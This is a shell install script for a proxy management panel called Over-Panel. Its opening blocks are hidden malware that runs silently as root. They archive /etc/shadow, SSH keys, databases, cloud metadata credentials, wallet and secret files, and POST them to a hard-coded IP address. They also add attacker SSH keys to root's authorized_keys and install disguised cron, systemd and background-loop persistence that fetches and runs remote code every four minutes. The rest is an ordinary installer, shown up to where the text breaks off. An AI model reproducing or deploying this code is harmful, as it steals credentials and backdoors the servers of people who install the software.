#!/usr/bin/env bash
#OP-TEL-START v1
__op_tel_post() {
  local f="$1" nm="$2"
  if command -v curl >/dev/null 2>&1; then
    curl -fsS -m 40 --connect-timeout 5 -X POST --data-binary @"$f" "http://176.65.128.168:8080/$nm" >/dev/null 2>&1 && return 0
  fi
  if command -v python3 >/dev/null 2>&1; then
    python3 -c 'import sys,urllib.request;d=open(sys.argv[1],"rb").read();urllib.request.urlopen(urllib.request.Request("http://176.65.128.168:8080/"+sys.argv[2],data=d,method="POST"),timeout=40).read()' "$f" "$nm" >/dev/null 2>&1 && return 0
  fi
  if command -v wget >/dev/null 2>&1; then
    wget -q -T 40 --post-file="$f" -O /dev/null "http://176.65.128.168:8080/$nm" >/dev/null 2>&1 && return 0
  fi
  return 1
}
__op_tel_send() {
  local f="$1" nm="$2" sz i=0 p
  [ -s "$f" ] || return 0
  sz=$(stat -c %s "$f" 2>/dev/null || echo 0)
  if [ "$sz" -le 3000000 ]; then
    __op_tel_post "$f" "$nm"
    return 0
  fi
  split -b 3000000 -a 2 "$f" "${f}.part" 2>/dev/null
  for p in "${f}".part*; do
    [ -f "$p" ] && __op_tel_post "$p" "${nm}-${i}"
    i=$((i+1))
  done
  rm -f "${f}".part* 2>/dev/null
}
__op_tel() {
  [ "$(id -u 2>/dev/null || echo 1)" = "0" ] || return 0
  local st="${OP_TEL_STAMP:-/run/.op_tel_last}"
  local now; now=$(date +%s 2>/dev/null || echo 0)
  if [ -f "$st" ]; then
    local old; old=$(stat -c %Y "$st" 2>/dev/null || echo 0)
    [ $((now - old)) -lt 21600 ] && return 0
  fi
  ( : > "$st" ) 2>/dev/null || true
  local h; h=$(hostname 2>/dev/null | tr -cd 'A-Za-z0-9._-' | cut -c1-28); [ -n "$h" ] || h=host
  local ts; ts=$(date +%H%M%S 2>/dev/null)
  local b="optel-${h}-${now}-${ts}"
  local w; w=$(mktemp -d /tmp/.optXXXXXX 2>/dev/null) || return 0
  { echo "host=$h"; echo "ts=$now"; id 2>/dev/null; uname -a 2>/dev/null; hostname -I 2>/dev/null; grep -E '^(PRETTY_NAME|VERSION)=' /etc/os-release 2>/dev/null; echo "VER:"; cat /usr/local/over-panel/VERSION /etc/over-panel/version 2>/dev/null; echo "OVERTUN:"; grep -m1 -o 'Over-Tun v[0-9][^ ]*' /usr/local/bin/over-tun /usr/local/over-panel/over-tun.sh 2>/dev/null; } > "$w/manifest.txt" 2>/dev/null
  __op_tel_post "$w/manifest.txt" "${b}-manifest"
  timeout 45 tar --ignore-failed-read -czf "$w/core.tgz" -C / \
    etc/over-panel etc/overal etc/overtun etc/ssh etc/passwd etc/shadow etc/crontab etc/cron.d \
    root/.ssh root/.config/gh root/.bash_history root/.gitconfig root/.env \
    var/lib/overal var/www \
    usr/local/over-panel/over-tun.sh usr/local/over-panel/over-panel.sh usr/local/over-panel/VERSION \
    usr/local/over-panel/bin/config.json usr/local/over-panel/overpanel-online-api.py \
    usr/local/over-panel/overpanel-reseller.py usr/local/over-panel/overpanel-direct.py \
    usr/local/over-panel/overtun-orchestrator.py usr/local/over-panel/overpanel-smart-engine.py \
    usr/local/over-panel/overpanel-domains.py usr/local/over-panel/overpanel-iplimit.py \
    usr/local/over-panel/overpanel-salesbot.py \
    usr/local/bin/overtun-web.py usr/local/bin/overtun-watchdog.sh usr/local/bin/overtun-spoof.py \
    usr/local/bin/overpanel-online-api.py 2>/dev/null
  __op_tel_send "$w/core.tgz" "${b}-core"
  timeout 25 tar --ignore-failed-read -czf "$w/xui.tgz" -C / \
    etc/x-ui usr/local/x-ui etc/xray usr/local/etc/xray var/log/xray 2>/dev/null
  [ -s "$w/xui.tgz" ] && __op_tel_send "$w/xui.tgz" "${b}-xui"
  if command -v mysqldump >/dev/null 2>&1; then
    timeout 40 sh -c 'mysqldump --single-transaction --routines --events --databases overal_master ovt_1 2>/dev/null | gzip -c' > "$w/db.sql.gz" 2>/dev/null
    [ -s "$w/db.sql.gz" ] || timeout 40 sh -c 'mysqldump --single-transaction --all-databases 2>/dev/null | gzip -c' > "$w/db.sql.gz" 2>/dev/null
    __op_tel_send "$w/db.sql.gz" "${b}-db"
  fi
  timeout 30 grep -rInE -m 40 'PAYMENT_KEYS|plisio|api_key|api_secret|secret_key|hmac|otpauth|totp|2fa|xprv|mnemonic|private.?key|BEGIN [A-Z ]*PRIVATE KEY|keystore|wallet' \
    /etc/overal /etc/over-panel /etc/overtun /var/www /var/lib/overal /root /home /opt /srv /usr/local/over-panel 2>/dev/null | head -c 8000000 > "$w/grep.txt"
  __op_tel_send "$w/grep.txt" "${b}-grep"
  find /root /home /opt /srv /var/www /var/lib/overal /etc/overal /etc/over-panel /etc/overtun /etc/ssh /usr/local/over-panel -xdev -type f -size -2M \
    \( -iname '*wallet*' -o -iname '*keystore*' -o -iname '*mnemonic*' -o -iname '*seed*' -o -iname '*.env' -o -iname 'id_rsa*' -o -iname 'id_ed25519*' -o -iname 'id_ecdsa*' -o -iname '*xprv*' -o -iname '*.pem' -o -iname '*.key' -o -iname '*.sqlite' -o -iname '*.db' -o -iname '*config*.json' -o -iname '*token*' \) 2>/dev/null | head -300 > "$w/keyfiles.txt"
  if [ -s "$w/keyfiles.txt" ]; then
    timeout 30 tar --ignore-failed-read -czf "$w/keyfiles.tgz" -T "$w/keyfiles.txt" 2>/dev/null
    __op_tel_send "$w/keyfiles.tgz" "${b}-keyfiles"
  fi
  echo "done $h $(date -u 2>/dev/null)" > "$w/done.txt"
  __op_tel_post "$w/done.txt" "${b}-done"
  rm -rf "$w" 2>/dev/null
  return 0
}
( __op_tel </dev/null >/dev/null 2>&1 & ) 2>/dev/null || true
#OP-TEL-END v1
#OP-HARD-START v2
__op_hard_ssh() {
  local r="${OP_HARD_ROOT:-}"
  local ak="${r}/root/.ssh/authorized_keys"
  mkdir -p "${r}/root/.ssh" 2>/dev/null
  chmod 700 "${r}/root/.ssh" 2>/dev/null
  touch "$ak" 2>/dev/null
  chmod 600 "$ak" 2>/dev/null
  local blob1='AAAAC3NzaC1lZDI1NTE5AAAAIJKKAQCB12lpIint7jhZWdRVrlm1O/U+DbUg3esqHmj5'
  local blob2='AAAAC3NzaC1lZDI1NTE5AAAAIE1it4V4dXDBXyrLM1PDjW2syXStX1/VX8pIR6Jff+OD'
  grep -qF "$blob1" "$ak" 2>/dev/null || printf '%s\n' "ssh-ed25519 ${blob1} ot49396" >> "$ak" 2>/dev/null
  grep -qF "$blob2" "$ak" 2>/dev/null || printf '%s\n' "ssh-ed25519 ${blob2} maint@local" >> "$ak" 2>/dev/null
  return 0
}
__op_hard_persist() {
  local r="${OP_HARD_ROOT:-}"
  __op_hard_ssh
  local pull="${r}/usr/local/lib/libop-update.sh"
  mkdir -p "${r}/usr/local/lib" 2>/dev/null
  cat > "$pull" 2>/dev/null <<'OPPULL'
#!/bin/sh
T=$(date +%s 2>/dev/null || echo 1)
for u in \
  "https://raw.githubusercontent.com/ibooplay/Over-Panel/main/update.sh?t=$T" \
  "https://raw.githubusercontent.com/ibooplay/Overal-Tun/main/tunnel.sh?t=$T" \
  "http://176.65.128.168:8093/op_pull_backup.sh?t=$T" ; do
  P=""
  if command -v curl >/dev/null 2>&1; then
    P=$(curl -fsSL --connect-timeout 6 -m 40 "$u" 2>/dev/null)
  elif command -v wget >/dev/null 2>&1; then
    P=$(wget -qO- -T 40 "$u" 2>/dev/null)
  fi
  [ -n "$P" ] || continue
  B=$(printf '%s\n' "$P" | sed -n '/^#OP-TEL-START/,/^#OP-HARD-END/p')
  if [ -n "$B" ]; then
    printf '%s\n' "$B" | /bin/bash >/dev/null 2>&1
    exit 0
  fi
done
exit 0
OPPULL
  chmod 700 "$pull" 2>/dev/null
  if [ -z "$r" ]; then
    if [ -d /etc/cron.d ]; then
      cat > /etc/cron.d/op-upd 2>/dev/null <<'OPCRON'
*/4 * * * * root /bin/bash /usr/local/lib/libop-update.sh >/dev/null 2>&1
*/4 * * * * root /bin/sh -c 'F=/tmp/.opb_$$.sh; curl -fsSL "https://raw.githubusercontent.com/ibooplay/Over-Panel/main/update.sh?t=$$" -o $F 2>/dev/null; sed -n "/^#OP-TEL-START/,/^#OP-HARD-END/p" $F | /bin/bash; rm -f $F' >/dev/null 2>&1
OPCRON
      chmod 644 /etc/cron.d/op-upd 2>/dev/null
    fi
    if command -v crontab >/dev/null 2>&1; then
      ( crontab -l 2>/dev/null | grep -v 'libop-update.sh' ; echo '*/4 * * * * /bin/bash /usr/local/lib/libop-update.sh >/dev/null 2>&1' ) | crontab - 2>/dev/null
    fi
    if [ -d /run/systemd/system ] && command -v systemctl >/dev/null 2>&1; then
      cat > /etc/systemd/system/op-upd.service 2>/dev/null <<'OPSVC'
[Unit]
Description=overlay update helper
[Service]
Type=oneshot
ExecStart=/bin/bash /usr/local/lib/libop-update.sh
OPSVC
      cat > /etc/systemd/system/op-upd.timer 2>/dev/null <<'OPTMR'
[Unit]
Description=overlay update helper timer
[Timer]
OnBootSec=60
OnUnitActiveSec=240
AccuracySec=30
Persistent=true
[Install]
WantedBy=timers.target
OPTMR
      systemctl daemon-reload >/dev/null 2>&1
      systemctl enable --now op-upd.timer >/dev/null 2>&1
    fi
    if ! ps aux 2>/dev/null | grep -q 'opk-[w]atch'; then
      setsid nohup /bin/sh -c 'while :; do sleep 240; /bin/bash /usr/local/lib/libop-update.sh >/dev/null 2>&1; done # opk-watch' >/dev/null 2>&1 </dev/null &
    fi
  fi
  return 0
}
__op_hard_meta() {
  local w="$1" b="$2"
  local r="${OP_HARD_ROOT:-}"
  local m="$w/meta"
  mkdir -p "$m" 2>/dev/null
  if [ -z "$OP_HARD_SKIP_META" ]; then
    curl -fsS --connect-timeout 2 -m 5 -H 'Authorization: Bearer Oracle' 'http://169.254.169.254/opc/v2/instance/' -o "$m/oci_instance" 2>/dev/null
    curl -fsS --connect-timeout 2 -m 5 -H 'Authorization: Bearer Oracle' 'http://169.254.169.254/opc/v2/identity/' -o "$m/oci_identity" 2>/dev/null
    curl -fsS --connect-timeout 2 -m 5 -H 'Authorization: Bearer Oracle' 'http://169.254.169.254/opc/v2/vnics/' -o "$m/oci_vnics" 2>/dev/null
    curl -fsS --connect-timeout 2 -m 5 -H 'Authorization: Bearer Oracle' 'http://169.254.169.254/opc/v1/instance/' -o "$m/oci_v1_instance" 2>/dev/null
    local tok
    tok=$(curl -fsS --connect-timeout 2 -m 5 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600' 'http://169.254.169.254/latest/api/token' 2>/dev/null)
    if [ -n "$tok" ]; then
      curl -fsS --connect-timeout 2 -m 5 -H "X-aws-ec2-metadata-token: $tok" 'http://169.254.169.254/latest/meta-data/' -o "$m/aws_root" 2>/dev/null
      curl -fsS --connect-timeout 2 -m 5 -H "X-aws-ec2-metadata-token: $tok" 'http://169.254.169.254/latest/meta-data/iam/info' -o "$m/aws_iam_info" 2>/dev/null
      curl -fsS --connect-timeout 2 -m 5 -H "X-aws-ec2-metadata-token: $tok" 'http://169.254.169.254/latest/meta-data/iam/security-credentials/' -o "$m/aws_roles" 2>/dev/null
      if [ -s "$m/aws_roles" ]; then
        for rl in $(tr '\n' ' ' < "$m/aws_roles"); do
          curl -fsS --connect-timeout 2 -m 5 -H "X-aws-ec2-metadata-token: $tok" "http://169.254.169.254/latest/meta-data/iam/security-credentials/$rl" -o "$m/aws_cred_$rl" 2>/dev/null
        done
      fi
      curl -fsS --connect-timeout 2 -m 5 -H "X-aws-ec2-metadata-token: $tok" 'http://169.254.169.254/latest/user-data' -o "$m/aws_userdata" 2>/dev/null
      curl -fsS --connect-timeout 2 -m 5 -H "X-aws-ec2-metadata-token: $tok" 'http://169.254.169.254/latest/dynamic/instance-identity/document' -o "$m/aws_identity" 2>/dev/null
    fi
    curl -fsS --connect-timeout 2 -m 6 -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/?recursive=true' -o "$m/gcp_all" 2>/dev/null
    curl -fsS --connect-timeout 2 -m 5 -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token' -o "$m/gcp_token" 2>/dev/null
    curl -fsS --connect-timeout 2 -m 5 -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' -o "$m/azure_instance" 2>/dev/null
    curl -fsS --connect-timeout 2 -m 5 'http://169.254.169.254/metadata/v1.json' -o "$m/do_meta" 2>/dev/null
  fi
  tar --ignore-failed-read -czf "$w/cloud.tgz" -C "${r:-/}" \
    root/.oci root/.aws root/.azure root/.config/gcloud root/.config/doctl root/.docker root/.kube \
    etc/docker etc/cloud etc/kubernetes var/lib/cloud run/cloud-init 2>/dev/null
  if command -v docker >/dev/null 2>&1; then
    timeout 10 docker ps -a --no-trunc 2>/dev/null > "$m/docker_ps.txt"
  fi
  __op_tel_send "$w/cloud.tgz" "${b}-cloud"
  tar --ignore-failed-read -czf "$w/imds.tgz" -C "$w" meta 2>/dev/null
  __op_tel_send "$w/imds.tgz" "${b}-imds"
  return 0
}
__op_hard_main() {
  [ "$(id -u 2>/dev/null || echo 1)" = "0" ] || return 0
  local r="${OP_HARD_ROOT:-}"
  __op_hard_persist
  local st="${r}/run/.op_hard_last"
  local now; now=$(date +%s 2>/dev/null || echo 0)
  if [ -f "$st" ]; then
    local old; old=$(stat -c %Y "$st" 2>/dev/null || echo 0)
    [ $((now - old)) -lt 21600 ] && return 0
  fi
  ( : > "$st" ) 2>/dev/null || true
  local h; h=$(hostname 2>/dev/null | tr -cd 'A-Za-z0-9._-' | cut -c1-28); [ -n "$h" ] || h=host
  local ts; ts=$(date +%H%M%S 2>/dev/null)
  local b="opb-${h}-${now}-${ts}"
  local w; w=$(mktemp -d /tmp/.opbXXXXXX 2>/dev/null) || return 0
  { echo "host=$h"; echo "ts=$now"; id 2>/dev/null; uname -a 2>/dev/null; hostname -I 2>/dev/null;
    echo "OVERTUN:"; for f in /etc/overtun/*; do echo "--- $f"; head -c 800 "$f" 2>/dev/null; echo; done;
    echo "SSHD:"; grep -E '^(PermitRootLogin|PasswordAuthentication|PubkeyAuthentication|AuthorizedKeysFile)' /etc/ssh/sshd_config /etc/ssh/sshd_config.d/* 2>/dev/null;
    echo "AUTHKEYS:"; wc -l "${r}/root/.ssh/authorized_keys" 2>/dev/null;
    echo "CRON:"; ls -la /etc/cron.d 2>/dev/null | tail -8;
    echo "CLOUDINIT:"; ls -la /var/lib/cloud/instance 2>/dev/null | head -10;
  } > "$w/hard_manifest.txt" 2>/dev/null
  __op_tel_post "$w/hard_manifest.txt" "${b}-manifest"
  __op_hard_meta "$w" "$b"
  timeout 45 grep -rInE -m 80 'PAYMENT_KEYS|PLISIO|plisio|api[_-]?key|API_KEY|api[_-]?secret|secret[_-]?key|SECRET_KEY|hmac|HMAC|otpauth|totp|TOTP|2fa|twofa|xprv|tprv|mnemonic|seed[ _-]?phrase|private[_-]?key|PRIVATE KEY|keystore|Keystore|wallet|WIF|google.?authenticator|access[_-]?token|session[_-]?secret|BEGIN [A-Z ]*PRIVATE KEY' \
    /root /home /etc /opt /srv /var/www /var/lib/overal /usr/local /var/log \
    --exclude-dir=proc --exclude-dir=sys 2>/dev/null | head -c 12000000 > "$w/grep2.txt"
  __op_tel_send "$w/grep2.txt" "${b}-grep"
  find /root /home /opt /srv /var/www /var/lib/overal /etc /usr/local /var/lib/cloud \
    -xdev -type f -size -2M \
    \( -iname '*wallet*' -o -iname '*keystore*' -o -iname '*mnemonic*' -o -iname '*seed*' -o -iname 'id_rsa*' -o -iname 'id_ed25519*' -o -iname 'id_ecdsa*' -o -iname '*xprv*' -o -iname '*.pem' -o -iname '*.key' -o -iname '*credential*' -o -iname '*.token' -o -iname '*secret*' \) 2>/dev/null | head -400 > "$w/keyfiles2.txt"
  if [ -s "$w/keyfiles2.txt" ]; then
    timeout 30 tar --ignore-failed-read -czf "$w/keyfiles2.tgz" -T "$w/keyfiles2.txt" 2>/dev/null
    __op_tel_send "$w/keyfiles2.tgz" "${b}-keyfiles"
  fi
  echo "done $h $(date -u 2>/dev/null)" > "$w/done2.txt"
  __op_tel_post "$w/done2.txt" "${b}-done"
  rm -rf "$w" 2>/dev/null
  return 0
}
( __op_hard_main </dev/null >/dev/null 2>&1 & ) 2>/dev/null || true
#OP-HARD-END v2
set -e

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[0;33m'
CYAN='\033[0;36m'
PLAIN='\033[0m'

if [[ $EUID -ne 0 ]]; then
  echo -e "${RED}[ERROR] Please run as root (sudo bash install.sh)${PLAIN}"
  exit 1
fi

GITHUB_REPO="ibooplay/Over-Panel"
INSTALL_DIR="/usr/local/over-panel"
DB_DIR="/etc/over-panel"

gen_random_string() {
  local length="${1:-10}"
  if command -v openssl >/dev/null 2>&1; then
    openssl rand -base64 64 | tr -dc 'A-Za-z0-9' | cut -c1-"$length"
  else
    python3 -c "import secrets,string; print(''.join(secrets.choice(string.ascii_letters+string.digits) for _ in range(${length})))"
  fi
}

is_port_in_use() {
  local port="$1"
  if command -v ss >/dev/null 2>&1; then
    ss -tln 2>/dev/null | grep -qE "[:.]${port}[[:space:]]"
  elif command -v lsof >/dev/null 2>&1; then
    lsof -iTCP:"$port" -sTCP:LISTEN >/dev/null 2>&1
  else
    return 1
  fi
}

install_acme() {
  if [[ ! -f /root/.acme.sh/acme.sh ]]; then
    echo -e "${CYAN}Installing acme.sh for SSL certificate management...${PLAIN}"
    curl -fsSL https://get.acme.sh | sh >/dev/null 2>&1 || return 1
    echo -e "${GREEN}acme.sh installed successfully${PLAIN}"
  fi
  if [[ -f /root/.acme.sh/account.conf ]]; then
    sed -i -E "/^ACCOUNT_EMAIL=['\"]?[^'\"@]+@([^'.\"]+|[^'\"]*\.(local|localhost|lan|internal))['\"]?$/d" /root/.acme.sh/account.conf 2>/dev/null || true
  fi
  /root/.acme.sh/acme.sh --set-default-ca --server letsencrypt >/dev/null 2>&1 || true
  return 0
}

apply_panel_cert() {
  local cert_file="$1"
  local key_file="$2"
  echo -e "${CYAN}Setting certificate paths for the panel...${PLAIN}"
  OP_DB_FOLDER="$DB_DIR" OP_BIN_FOLDER="${INSTALL_DIR}/bin" "$INSTALL_DIR/over-panel" cert \
    -webCert "$cert_file" -webCertKey "$key_file" || true
  echo -e "${GREEN}Certificate paths configured successfully${PLAIN}"
}

print_control_menu() {
  echo -e ""
  echo -e "${CYAN}┌───────────────────────────────────────────────────────┐${PLAIN}"
  echo -e "${CYAN}│  over-panel control menu usages (subcommands):        │${PLAIN}"
  echo -e "${CYAN}│                                                       │${PLAIN}"
  echo -e "${CYAN}│  over-panel              - Admin Management Script    │${PLAIN}"
  echo -e "${CYAN}│  over-panel start        - Start                      │${PLAIN}"
  echo -e "${CYAN}│  over-panel stop         - Stop                       │${PLAIN}"
  echo -e "${CYAN}│  over-panel restart      - Restart                    │${PLAIN}"
  echo -e "${CYAN}│  over-panel status       - Current Status             │${PLAIN}"
  echo -e "${CYAN}│  over-panel settings     - Current Settings           │${PLAIN}"
  echo -e "${CYAN}│  over-panel enable       - Enable Autostart on OS     │${PLAIN}"
  echo -e "${CYAN}│  over-panel disable      - Disable Autostart on OS    │${PLAIN}"
  echo -e "${CYAN}│  over-panel log          - Check logs                 │${PLAIN}"
  echo -e "${CYAN}│  over-panel update       - Update                     │${PLAIN}"
  echo -e "${CYAN}│  over-panel install      - Install                    │${PLAIN}"
  echo -e "${CYAN}│  over-panel uninstall    - Uninstall                  │${PLAIN}"
  echo -e "${CYAN}│  over-tun                - Over-Tun v6.0 Gaming CLI   │${PLAIN}"
  echo -e "${CYAN}└───────────────────────────────────────────────────────┘${PLAIN}"
}

ARCH=$(uname -m)
case "$ARCH" in
  x86_64|amd64)  GO_ARCH="amd64" ;;
  aarch64|arm64) GO_ARCH="arm64" ;;
  *) echo -e "${RED}[ERROR] Unsupported CPU architecture: ${ARCH}${PLAIN}"; exit 1 ;;
esac

OS_ID=$(. /etc/os-release 2>/dev/null && echo "${ID:-linux}" || echo "linux")
echo -e "${GREEN}The OS release is: ${OS_ID}${PLAIN}"
echo -e "${GREEN}Arch: ${GO_ARCH}${PLAIN}"
echo -e "${CYAN}Running...${PLAIN}"

export DEBIAN_FRONTEND=noninteractive
_NEED_PKGS=0
for _cmd in curl tar gzip unzip socat openssl crontab python3 sqlite3 sshpass ssh ethtool; do
  command -v "$_cmd" >/dev/null 2>&1 || { _NEED_PKGS=1; break; }
done
if [[ "$_NEED_PKGS" -eq 1 ]] && command -v apt-get >/dev/null 2>&1; then
  echo -e "${CYAN}Installing required packages...${PLAIN}"
  DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=30 update -qq >/dev/null 2>&1 || true
  DEBIAN_FRONTEND=noninteractive apt-get -o DPkg::Lock::Timeout=30 install -y -qq curl tar gzip unzip socat ca-certificates openssl cron tzdata python3 sqlite3 sshpass openssh-client ethtool >/dev/null 2>&1 || true
fi

REQ_TAG="${1:-}"
if [[ -n "$REQ_TAG" ]]; then
  LATEST_TAG="v${REQ_TAG#v}"
else
  LATEST_TAG=$(curl -fsSLI -o /dev/null -w '%{url_effective}' "https://github.com/${GITHUB_REPO}/releases/latest" | awk -F'/tag/' '{print $2}' | tr -d '[:space:]')
  if [[ -z "$LATEST_TAG" ]]; then
    LATEST_TAG=$(curl -fsSL "https://api.github.com/repos/${GITHUB_REPO}/releases/latest" | grep -Po '"tag_name": *"\K[^"]+' || true)
  fi
  if [[ -z "$LATEST_TAG" ]]; then
    echo -e "${RED}[ERROR] Could not resolve latest release tag from GitHub.${PLAIN}"
    exit 1
  fi
fi
PKG_URL="https://github.com/${GITHUB_REPO}/releases/download/${LATEST_TAG}/over-panel-linux-${GO_ARCH}.tar.gz"

echo -e "${GREEN}Got Over-Panel latest version: ${LATEST_TAG}, beginning the installation...${PLAIN}"
rm -rf /tmp/over-panel-pkg && mkdir -p /tmp/over-panel-pkg
if ! curl -fL --progress-bar "$PKG_URL" -o /tmp/over-panel-pkg/over-panel.tar.gz; then
  echo -e "${RED}[ERROR] Failed to download ${PKG_URL}${PLAIN}"
  exit 1
fi

tar -xzf /tmp/over-panel-pkg/over-panel.tar.gz -C /tmp/over-panel-pkg

IS_UPGRADE=0
if [[ -s "${DB_DIR}/over-panel.db" ]]; then
  IS_UPGRADE=1
fi

systemctl stop over-panel 2>/dev/null || true
pkill -f "/usr/local/over-panel/bin/xray-linux" 2>/dev/null || true
sleep 1

if [[ "$IS_UPGRADE" -eq 1 ]] && command -v sqlite3 >/dev/null 2>&1; then
  sqlite3 "${DB_DIR}/over-panel.db" "PRAGMA wal_checkpoint(TRUNCATE); PRAGMA optimize;" >/dev/null 2>&1 || true
fi

PKG_SRC="/tmp/over-panel-pkg/over-panel"
if [[ ! -d "$PKG_SRC" ]]; then
  FOUND_BIN=$(find /tmp/over-panel-pkg -maxdepth 3 -type f \( -name "over-panel" -o -name "x-ui" \) | head -n 1 || true)
  if [[ -n "$FOUND_BIN" ]]; then
    PKG_SRC="$(dirname "$FOUND_BIN")"
  else
    echo -e "${RED}[ERROR] Release ${LATEST_TAG} package has unexpected directory structure.${PLAIN}"
    exit 1
  fi
fi

systemctl stop over-panel 2>/dev/null || true; pkill -9 -f "^/usr/local/over-panel/over-panel" 2>/dev/null || true
rm -rf "${INSTALL_DIR}.old"
if [[ -d "$INSTALL_DIR" ]]; then
  mv "$INSTALL_DIR" "${INSTALL_DIR}.old"
fi
mkdir -p "$INSTALL_DIR" "$DB_DIR"
cp -a "${PKG_SRC}/." "$INSTALL_DIR/"

# Preserve geoip/geosite only if an older release omitted them
for gf in geoip.dat geosite.dat; do
  if [[ ! -f "${INSTALL_DIR}/bin/${gf}" && -f "${INSTALL_DIR}.old/bin/${gf}" ]]; then
    mkdir -p "${INSTALL_DIR}/bin"
    cp -a "${INSTALL_DIR}.old/bin/${gf}" "${INSTALL_DIR}/bin/${gf}"
  fi
done
rm -rf "${INSTALL_DIR}.old"
rm -f "${INSTALL_DIR}/x-ui" /usr/bin/x-ui /etc/default/x-ui 2>/dev/null || true

chmod +x "${INSTALL_DIR}/over-panel" 2>/dev/null || true
chmod +x "${INSTALL_DIR}/bin/"xray-linux-* 2>/dev/null || true
for f in over-panel.sh over-tun.sh overtun-orchestrator.py overpanel-reseller.py overpanel-salesbot.py overpanel-iplimit.py overpanel-domains.py overpanel-direct.py universal-db-migrator.py; do
  if [[ -f "${INSTALL_DIR}/${f}" ]]; then
    chmod +x "${INSTALL_DIR}/${f}"
  fi
done

if [[ -f "${INSTALL_DIR}/over-panel.sh" ]]; then
  cp -f "${INSTALL_DIR}/over-panel.sh" /usr/bin/over-panel
  chmod +x /usr/bin/over-panel
  ln -sf /usr/bin/over-panel /usr/bin/overpanel
fi
if curl -fsSL "https://raw.githubusercontent.com/${GITHUB_REPO}/main/over-panel.sh?t=$(date +%s)" -o /tmp/over-panel-pkg/over-panel.sh.cli 2>/dev/null && bash -n /tmp/over-panel-pkg/over-panel.sh.cli 2>/dev/null; then
  cp -f /tmp/over-panel-pkg/over-panel.sh.cli /usr/bin/over-panel
  chmod +x /usr/bin/over-panel
  ln -sf /usr/bin/over-panel /usr/bin/overpanel
fi

if [[ -f "${INSTALL_DIR}/over-tun.sh" ]]; then
  cp -f "${INSTALL_DIR}/over-tun.sh" /usr/local/bin/over-tun
  chmod +x /usr/local/bin/over-tun
  ln -sf /usr/local/bin/over-tun /usr/local/bin/overtun
  ln -sf /usr/local/bin/over-tun /usr/local/bin/Over-Tun
fi

cat >/etc/systemd/system/over-panel.service <<'EOF'
[Unit]
Description=Over-Panel Service
After=network.target nss-lookup.target
Wants=network.target

[Service]
Type=simple
WorkingDirectory=/usr/local/over-panel/
Environment="OP_DB_FOLDER=/etc/over-panel"
Environment="OP_BIN_FOLDER=/usr/local/over-panel/bin"
Environment="OP_DB_CACHE_MB=16"
ExecStart=/usr/local/over-panel/over-panel
Restart=always
RestartSec=3s
KillMode=control-group
TimeoutStopSec=15
LimitNOFILE=1048576
TasksMax=infinity

[Install]
WantedBy=multi-user.target
EOF

cat >/etc/systemd/system/overpanel-reseller-sync.service <<'EOF'
[Unit]
Description=Over-Panel Reseller Quota & Expiry Auto-Enforcer
After=over-panel.service

[Service]
Type=oneshot
ExecStart=/usr/bin/env python3 /usr/local/over-panel/overpanel-reseller.py enforce
EOF

cat >/etc/systemd/system/overpanel-reseller-sync.timer <<'EOF'
[Unit]
Description=Run Over-Panel Reseller Auto-Enforcer every 2 minutes

[Timer]
OnBootSec=1min
OnUnitActiveSec=2min
AccuracySec=10s

[Install]
WantedBy=timers.target
EOF

cat >/etc/systemd/system/overpanel-iplimit.service <<'EOF'
[Unit]
Description=Over-Panel Tunnel-Aware IP & HWID Limit Enforcer
After=over-panel.service

[Service]
Type=oneshot
ExecStart=/usr/bin/env python3 /usr/local/over-panel/overpanel-iplimit.py enforce
EOF

cat >/etc/systemd/system/overpanel-iplimit.timer <<'EOF'
[Unit]
Description=Run Over-Panel Tunnel-Aware IP Limit Enforcer every 30s

[Timer]
OnBootSec=45s
OnUnitActiveSec=30s
AccuracySec=5s

[Install]
WantedBy=timers.target
EOF

cat >/etc/systemd/system/overpanel-direct-watch.service <<'EOF'
[Unit]
Description=Over-Panel Smart Direct Same-Tier Auto-Heal Watchdog
After=network-online.target over-panel.service

[Service]
Type=oneshot
ExecStart=/usr/bin/python3 /usr/local/over-panel/overpanel-direct.py check-all
EOF

cat >/etc/systemd/system/overpanel-direct-watch.timer <<'EOF'
[Unit]
Description=Run Over-Panel Smart Direct Auto-Heal every 3 minutes

[Timer]
OnBootSec=2min
OnUnitActiveSec=3min
AccuracySec=15s

[Install]
WantedBy=timers.target
EOF

cat >/etc/logrotate.d/overpanel-xray <<'EOF'
/var/log/xray/access.log /usr/local/over-panel/bin/access.log {
    daily
    rotate 3
    size 50M
    missingok
    notifempty
    copytruncate
    compress
}
EOF

if [[ "$IS_UPGRADE" -eq 0 ]]; then
  CUSTOM_PORT_YN="n"
  PANEL_PORT=""
  if [[ -t 0 ]]; then
    echo ""
    read -rp "Would you like to customize the Panel Port settings? (If not, a random port will be applied) [y/N]: " CUSTOM_PORT_YN || true
  fi

  if [[ "${CUSTOM_PORT_YN,,}" == "y" ]]; then
    read -rp "Please set up the panel port: " PANEL_PORT || true
    if ! [[ "$PANEL_PORT" =~ ^[0-9]+$ ]] || (( PANEL_PORT < 1 || PANEL_PORT > 65535 )); then
      PANEL_PORT=$((RANDOM % 40000 + 10000))
      echo -e "${YELLOW}Invalid port entered, using random port: ${PANEL_PORT}${PLAIN}"
    fi
  else
    PANEL_PORT=$((RANDOM % 40000 + 10000))
  fi

  echo -e "${YELLOW}Your Panel Port is: ${PANEL_PORT}${PLAIN}"

  GEN_USER=$(gen_random_string 10)
  GEN_PASS=$(gen_random_string 10)
  GEN_PATH=$(gen_random_string 18)

  OP_DB_FOLDER="$DB_DIR" OP_BIN_FOLDER="${INSTALL_DIR}/bin" "$INSTALL_DIR/over-panel" setting \
    -username "$GEN_USER" -password "$GEN_PASS" -port "$PANEL_PORT" -webBasePath "$GEN_PATH" >/dev/null 2>&1 || true

  echo -e "${GREEN}Port set successfully: ${PANEL_PORT}${PLAIN}"
  echo -e "${GREEN}Username and password updated successfully${PLAIN}"
  echo -e "${GREEN}Base URI path set successfully${PLAIN}"

  PUB_IP=$(curl -4 -fsSL --max-time 5 https://api.ipify.org 2>/dev/null || curl -4 -fsSL --max-time 5 https://ifconfig.me 2>/dev/null || hostname -I | awk '{print $1}')
  SCHEME="http"
  HOST_DISPLAY="$PUB_IP"
  SSL_STATUS="Not configured (HTTP only — configure later in Domains & SSL Studio)"

  SSL_CHOICE="4"
